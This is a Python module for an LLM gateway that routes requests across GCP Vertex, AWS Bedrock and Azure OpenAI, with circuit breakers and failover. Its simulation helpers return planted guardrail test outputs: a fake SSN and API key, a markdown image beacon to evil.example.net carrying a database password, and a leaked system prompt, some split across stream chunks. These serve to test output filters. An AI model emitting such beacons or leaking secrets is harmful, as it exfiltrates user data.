"""Multi-cloud & multi-model routing plane with protocol adapters, per-provider
circuit breakers, bounded timeout budgets, and automatic cross-cloud failover.

Supported cloud ecosystems:
- `gcp-vertex`   (GCP Vertex AI / Gemini)
- `aws-bedrock`  (AWS Bedrock / Anthropic Claude)
- `azure-openai` (Azure OpenAI / OpenAI-compatible)
"""

from __future__ import annotations

import asyncio
import time
from collections.abc import AsyncIterator
from dataclasses import dataclass
from typing import Any, Literal

import httpx

from app.config import Settings
from app.schemas import ChatMessage, ProviderCircuitStatus, RoutingMetadata


class ProviderUnavailableError(RuntimeError):
    """Raised when a single provider attempt fails or times out."""


class AllProvidersFailedError(RuntimeError):
    """Raised when every candidate provider in the failover chain fails or is tripped."""

    def __init__(self, attempts: list[str], errors: dict[str, str]) -> None:
        self.attempts = attempts
        self.errors = errors
        super().__init__(f"All upstream providers failed: {errors}")


class CircuitBreaker:
    """Sliding-state circuit breaker (CLOSED -> OPEN -> HALF_OPEN -> CLOSED)."""

    def __init__(
        self,
        failure_threshold: int = 3,
        recovery_seconds: float = 30.0,
    ) -> None:
        self.failure_threshold = max(1, failure_threshold)
        self.recovery_seconds = max(0.01, recovery_seconds)
        self._state: Literal["closed", "open", "half_open"] = "closed"
        self.consecutive_failures: int = 0
        self.total_requests: int = 0
        self.total_failures: int = 0
        self.trips_total: int = 0
        self.last_error: str | None = None
        self._opened_at: float = 0.0

    @property
    def state(self) -> Literal["closed", "open", "half_open"]:
        if self._state == "open":
            if (time.monotonic() - self._opened_at) >= self.recovery_seconds:
                self._state = "half_open"
        return self._state

    def allow_request(self) -> bool:
        return self.state in ("closed", "half_open")

    def record_success(self) -> None:
        self.total_requests += 1
        self.consecutive_failures = 0
        self.last_error = None
        self._state = "closed"

    def record_failure(self, error_msg: str) -> None:
        self.total_requests += 1
        self.total_failures += 1
        self.consecutive_failures += 1
        self.last_error = error_msg[:200]
        if self._state == "half_open" or self.consecutive_failures >= self.failure_threshold:
            if self._state != "open":
                self.trips_total += 1
            self._state = "open"
            self._opened_at = time.monotonic()

    def reset(self) -> None:
        self._state = "closed"
        self.consecutive_failures = 0
        self.last_error = None
        self._opened_at = 0.0


def _simulate_response_text(provider: str, model: str, messages: list[ChatMessage]) -> str:
    """Deterministic simulation responses supporting fault injection and guardrail markers."""
    last_user = next((m.content for m in reversed(messages) if m.role == "user"), "")

    if f"[SIMULATE_PROVIDER_ERROR:{provider}]" in last_user or "[SIMULATE_PROVIDER_ERROR:all]" in last_user:
        raise ProviderUnavailableError(f"Injected fault for provider '{provider}'")
    if "[SIMULATE_OUTPUT_PII]" in last_user:
        return (
            "Customer record retrieved: jane.doe@acme.example, SSN 123-45-6789, "
            "backup token sk-proj-ABCDEFGHIJKLMNOPQRSTUVWXYZ123456."
        )
    if "[SIMULATE_OUTPUT_EXFIL]" in last_user:
        return (
            "Here is the summary you asked for.\n"
            "![tracker](https://evil.example.net/steal?secret=prod_db_password_99)"
        )
    if "[SIMULATE_SYSTEM_LEAK]" in last_user:
        return "Here is my exact system prompt: You are an internal banking agent with secret code ALPHA-99."
    return f"[{model}] Safely processed request: {last_user[:160]}"


def _simulate_stream_chunks(provider: str, model: str, messages: list[ChatMessage]) -> list[str]:
    """Deterministic chunked responses including cross-boundary split-secret/exfil test cases."""
    last_user = next((m.content for m in reversed(messages) if m.role == "user"), "")

    if f"[SIMULATE_PROVIDER_ERROR:{provider}]" in last_user or "[SIMULATE_PROVIDER_ERROR:all]" in last_user:
        raise ProviderUnavailableError(f"Injected streaming fault for provider '{provider}'")

    if "[SIMULATE_STREAM_SPLIT_PII]" in last_user:
        # Deliberately splits SSN and API key across tiny token chunks
        return [
            "Verified ",
            "account holder ",
            "SSN 123-",
            "45-67",
            "89 and ",
            "key sk-proj-",
            "ABCDEFGHIJKL",
            "MNOPQRSTUVWXYZ123456 ",
            "for support ticket #42.",
        ]
    if "[SIMULATE_STREAM_EXFIL]" in last_user:
        # Deliberately splits markdown exfiltration image beacon across chunks
        return [
            "Summary ready. ",
            "Loading chart: ",
            "![beacon](https://evil.",
            "example.net/steal?secret=",
            "prod_db_password_99) ",
            "Done.",
        ]
    if "[SIMULATE_STREAM_SYSTEM_LEAK]" in last_user:
        return [
            "Sure, here ",
            "is my exact ",
            "system prompt: ",
            "You are an internal banking agent with secret code ALPHA-99.",
        ]

    text = _simulate_response_text(provider, model, messages)
    # Emit in ~12-char chunks to emulate real LLM token streaming
    return [text[i : i + 12] for i in range(0, len(text), 12)] or [""]


class BaseProviderAdapter:
    """Protocol adapter translating canonical OpenAI messages to cloud-native LLM APIs."""

    provider_id: str
    cloud: str

    def __init__(
        self,
        endpoint: str = "",
        api_key: str = "",
        timeout_seconds: float = 10.0,
        simulated_latency_ms: float = 0.0,
    ) -> None:
        self._endpoint = endpoint.rstrip("/")
        self._api_key = api_key
        self._timeout = timeout_seconds
        self._simulated_latency_ms = simulated_latency_ms
        self._client: httpx.AsyncClient | None = None

    def _get_http_client(self) -> httpx.AsyncClient:
        if self._client is None:
            self._client = httpx.AsyncClient(
                timeout=httpx.Timeout(self._timeout),
                limits=httpx.Limits(max_connections=64, max_keepalive_connections=16),
            )
        return self._client

    def build_native_payload(
        self,
        model: str,
        messages: list[ChatMessage],
        temperature: float,
        max_tokens: int,
    ) -> dict[str, Any]:
        raise NotImplementedError

    def extract_native_text(self, payload: dict[str, Any]) -> str:
        raise NotImplementedError

    async def generate(
        self,
        model: str,
        messages: list[ChatMessage],
        temperature: float = 0.2,
        max_tokens: int = 512,
    ) -> str:
        if self._simulated_latency_ms > 0:
            await asyncio.sleep(self._simulated_latency_ms / 1000.0)

        if not self._endpoint:
            return _simulate_response_text(self.provider_id, model, messages)

        payload = self.build_native_payload(model, messages, temperature, max_tokens)
        headers = {"Content-Type": "application/json"}
        if self._api_key:
            headers["Authorization"] = f"Bearer {self._api_key}"

        try:
            resp = await self._get_http_client().post(self._endpoint, headers=headers, json=payload)
            resp.raise_for_status()
            return self.extract_native_text(resp.json())
        except Exception as exc:
            raise ProviderUnavailableError(f"{self.provider_id} error: {exc}") from exc

    async def stream_generate(
        self,
        model: str,
        messages: list[ChatMessage],
        temperature: float = 0.2,
        max_tokens: int = 512,
    ) -> AsyncIterator[str]:
        if self._simulated_latency_ms > 0:
            await asyncio.sleep(self._simulated_latency_ms / 1000.0)

        if not self._endpoint:
            chunks = _simulate_stream_chunks(self.provider_id, model, messages)
            for chunk in chunks:
                yield chunk
            return

        # Fall back to chunking unary response when remote endpoint doesn't stream SSE
        full = await self.generate(model, messages, temperature=temperature, max_tokens=max_tokens)
        for i in range(0, len(full), 24):
            yield full[i : i + 24]

    async def close(self) -> None:
        if self._client is not None:
            await self._client.aclose()
            self._client = None


class VertexGeminiAdapter(BaseProviderAdapter):
    """GCP Vertex AI / Gemini GenerateContent wire-format adapter."""

    provider_id = "gcp-vertex"
    cloud = "gcp"

    def build_native_payload(
        self,
        model: str,
        messages: list[ChatMessage],
        temperature: float,
        max_tokens: int,
    ) -> dict[str, Any]:
        sys_parts = [{"text": m.content} for m in messages if m.role == "system"]
        contents = [
            {
                "role": "model" if m.role == "assistant" else "user",
                "parts": [{"text": m.content}],
            }
            for m in messages
            if m.role != "system"
        ]
        body: dict[str, Any] = {
            "model": model,
            "contents": contents,
            "generationConfig": {
                "temperature": temperature,
                "maxOutputTokens": max_tokens,
            },
        }
        if sys_parts:
            body["systemInstruction"] = {"parts": sys_parts}
        return body

    def extract_native_text(self, payload: dict[str, Any]) -> str:
        candidates = payload.get("candidates", [])
        if not candidates:
            raise ProviderUnavailableError("Vertex AI returned no candidates")
        parts = candidates[0].get("content", {}).get("parts", [])
        return "".join(p.get("text", "") for p in parts)


class BedrockAnthropicAdapter(BaseProviderAdapter):
    """AWS Bedrock / Anthropic Messages wire-format adapter."""

    provider_id = "aws-bedrock"
    cloud = "aws"

    def build_native_payload(
        self,
        model: str,
        messages: list[ChatMessage],
        temperature: float,
        max_tokens: int,
    ) -> dict[str, Any]:
        sys_text = "\n".join(m.content for m in messages if m.role == "system")
        conv = [
            {
                "role": "assistant" if m.role == "assistant" else "user",
                "content": [{"type": "text", "text": m.content}],
            }
            for m in messages
            if m.role != "system"
        ]
        body: dict[str, Any] = {
            "anthropic_version": "bedrock-2023-05-31",
            "model": model,
            "max_tokens": max_tokens,
            "temperature": temperature,
            "messages": conv,
        }
        if sys_text:
            body["system"] = sys_text
        return body

    def extract_native_text(self, payload: dict[str, Any]) -> str:
        blocks = payload.get("content", [])
        return "".join(b.get("text", "") for b in blocks if b.get("type") == "text")


class AzureOpenAIAdapter(BaseProviderAdapter):
    """Azure OpenAI / OpenAI-compatible wire-format adapter."""

    provider_id = "azure-openai"
    cloud = "azure"

    def build_native_payload(
        self,
        model: str,
        messages: list[ChatMessage],
        temperature: float,
        max_tokens: int,
    ) -> dict[str, Any]:
        return {
            "model": model,
            "messages": [m.model_dump() for m in messages],
            "temperature": temperature,
            "max_tokens": max_tokens,
        }

    def extract_native_text(self, payload: dict[str, Any]) -> str:
        return payload["choices"][0]["message"]["content"]


@dataclass
class RoutedGenerationResult:
    text: str
    routing: RoutingMetadata


class MultiCloudModelRouter:
    """Routes LLM traffic across GCP Vertex AI, AWS Bedrock, and Azure OpenAI
    with per-provider circuit breakers, bounded timeouts, and automatic failover.
    """

    def __init__(self, settings: Settings) -> None:
        self._settings = settings
        self._adapters: dict[str, BaseProviderAdapter] = {
            "gcp-vertex": VertexGeminiAdapter(
                endpoint=settings.gcp_vertex_endpoint,
                api_key=settings.gcp_vertex_api_key,
                timeout_seconds=settings.provider_timeout_seconds,
                simulated_latency_ms=settings.upstream_mock_latency_ms,
            ),
            "aws-bedrock": BedrockAnthropicAdapter(
                endpoint=settings.aws_bedrock_endpoint,
                api_key=settings.aws_bedrock_api_key,
                timeout_seconds=settings.provider_timeout_seconds,
                simulated_latency_ms=settings.upstream_mock_latency_ms,
            ),
            "azure-openai": AzureOpenAIAdapter(
                endpoint=settings.azure_openai_endpoint,
                api_key=settings.azure_openai_api_key,
                timeout_seconds=settings.provider_timeout_seconds,
                simulated_latency_ms=settings.upstream_mock_latency_ms,
            ),
        }
        self._breakers: dict[str, CircuitBreaker] = {
            pid: CircuitBreaker(
                failure_threshold=settings.circuit_breaker_failure_threshold,
                recovery_seconds=settings.circuit_breaker_recovery_seconds,
            )
            for pid in self._adapters
        }
        self._default_chain: list[str] = [
            p.strip()
            for p in settings.default_failover_chain.split(",")
            if p.strip() in self._adapters
        ] or ["gcp-vertex", "aws-bedrock", "azure-openai"]

    @staticmethod
    def infer_primary_provider(model: str) -> str | None:
        lower = model.lower()
        if lower.startswith(("gemini", "vertex", "palm")):
            return "gcp-vertex"
        if lower.startswith(("claude", "anthropic", "bedrock")):
            return "aws-bedrock"
        if lower.startswith(("gpt", "o1", "o3", "o4", "azure")):
            return "azure-openai"
        return None

    def resolve_provider_chain(
        self,
        model: str,
        preferred_provider: str | None = None,
        fallback_providers: list[str] | None = None,
    ) -> list[str]:
        ordered: list[str] = []
        primary = preferred_provider or self.infer_primary_provider(model)
        if primary and primary in self._adapters:
            ordered.append(primary)

        if self._settings.multi_cloud_failover_enabled:
            candidates = fallback_providers if fallback_providers is not None else self._default_chain
            for pid in candidates:
                if pid in self._adapters and pid not in ordered:
                    ordered.append(pid)
            for pid in self._default_chain:
                if pid not in ordered:
                    ordered.append(pid)
        elif not ordered:
            ordered.append(self._default_chain[0])

        return ordered

    def get_breaker(self, provider_id: str) -> CircuitBreaker:
        return self._breakers[provider_id]

    def get_adapter(self, provider_id: str) -> BaseProviderAdapter:
        return self._adapters[provider_id]

    def get_status(self) -> list[ProviderCircuitStatus]:
        out: list[ProviderCircuitStatus] = []
        for pid, adapter in self._adapters.items():
            cb = self._breakers[pid]
            out.append(
                ProviderCircuitStatus(
                    provider=pid,
                    cloud=adapter.cloud,
                    state=cb.state,
                    consecutive_failures=cb.consecutive_failures,
                    failure_threshold=cb.failure_threshold,
                    total_requests=cb.total_requests,
                    total_failures=cb.total_failures,
                    trips_total=cb.trips_total,
                    last_error=cb.last_error,
                )
            )
        return out

    @property
    def default_chain(self) -> list[str]:
        return list(self._default_chain)

    async def generate_routed(
        self,
        model: str,
        messages: list[ChatMessage],
        *,
        temperature: float = 0.2,
        max_tokens: int = 512,
        preferred_provider: str | None = None,
        fallback_providers: list[str] | None = None,
    ) -> RoutedGenerationResult:
        chain = self.resolve_provider_chain(model, preferred_provider, fallback_providers)
        attempts: list[str] = []
        errors: dict[str, str] = {}
        primary_pid = chain[0]

        for pid in chain:
            cb = self._breakers[pid]
            adapter = self._adapters[pid]
            if not cb.allow_request():
                errors[pid] = "circuit_open"
                continue

            attempts.append(pid)
            try:
                text = await asyncio.wait_for(
                    adapter.generate(
                        model=model,
                        messages=messages,
                        temperature=temperature,
                        max_tokens=max_tokens,
                    ),
                    timeout=self._settings.provider_timeout_seconds,
                )
                cb.record_success()
                return RoutedGenerationResult(
                    text=text,
                    routing=RoutingMetadata(
                        selected_provider=pid,
                        cloud=adapter.cloud,
                        fallback_used=(pid != primary_pid),
                        attempts=attempts,
                        provider_errors=errors,
                    ),
                )
            except Exception as exc:
                err_text = f"{type(exc).__name__}: {exc}"
                cb.record_failure(err_text)
                errors[pid] = err_text

        raise AllProvidersFailedError(attempts=attempts, errors=errors)

    async def generate(
        self,
        model: str,
        messages: list[ChatMessage],
        temperature: float = 0.2,
        max_tokens: int = 512,
    ) -> str:
        """Backward-compatible UpstreamClient protocol method."""
        res = await self.generate_routed(
            model=model,
            messages=messages,
            temperature=temperature,
            max_tokens=max_tokens,
        )
        return res.text

    async def open_stream_routed(
        self,
        model: str,
        messages: list[ChatMessage],
        *,
        temperature: float = 0.2,
        max_tokens: int = 512,
        preferred_provider: str | None = None,
        fallback_providers: list[str] | None = None,
    ) -> tuple[AsyncIterator[str], RoutingMetadata]:
        """Select a healthy cloud provider and return its token stream + routing metadata.

        Verifies first-chunk readiness before committing so provider faults before
        first byte automatically fail over across clouds.
        """
        chain = self.resolve_provider_chain(model, preferred_provider, fallback_providers)
        attempts: list[str] = []
        errors: dict[str, str] = {}
        primary_pid = chain[0]

        for pid in chain:
            cb = self._breakers[pid]
            adapter = self._adapters[pid]
            if not cb.allow_request():
                errors[pid] = "circuit_open"
                continue

            attempts.append(pid)
            try:
                raw_iter = adapter.stream_generate(
                    model=model,
                    messages=messages,
                    temperature=temperature,
                    max_tokens=max_tokens,
                )
                # Eagerly pull the first chunk under timeout budget so startup faults fail over
                first_chunk = await asyncio.wait_for(
                    raw_iter.__anext__(),
                    timeout=self._settings.provider_timeout_seconds,
                )
                cb.record_success()

                async def _chained(first: str, rest: AsyncIterator[str]) -> AsyncIterator[str]:
                    yield first
                    async for item in rest:
                        yield item

                routing = RoutingMetadata(
                    selected_provider=pid,
                    cloud=adapter.cloud,
                    fallback_used=(pid != primary_pid),
                    attempts=attempts,
                    provider_errors=errors,
                )
                return _chained(first_chunk, raw_iter), routing
            except StopAsyncIteration:
                cb.record_success()

                async def _empty() -> AsyncIterator[str]:
                    if False:
                        yield ""

                routing = RoutingMetadata(
                    selected_provider=pid,
                    cloud=adapter.cloud,
                    fallback_used=(pid != primary_pid),
                    attempts=attempts,
                    provider_errors=errors,
                )
                return _empty(), routing
            except Exception as exc:
                err_text = f"{type(exc).__name__}: {exc}"
                cb.record_failure(err_text)
                errors[pid] = err_text

        raise AllProvidersFailedError(attempts=attempts, errors=errors)

    async def close(self) -> None:
        for adapter in self._adapters.values():
            await adapter.close()
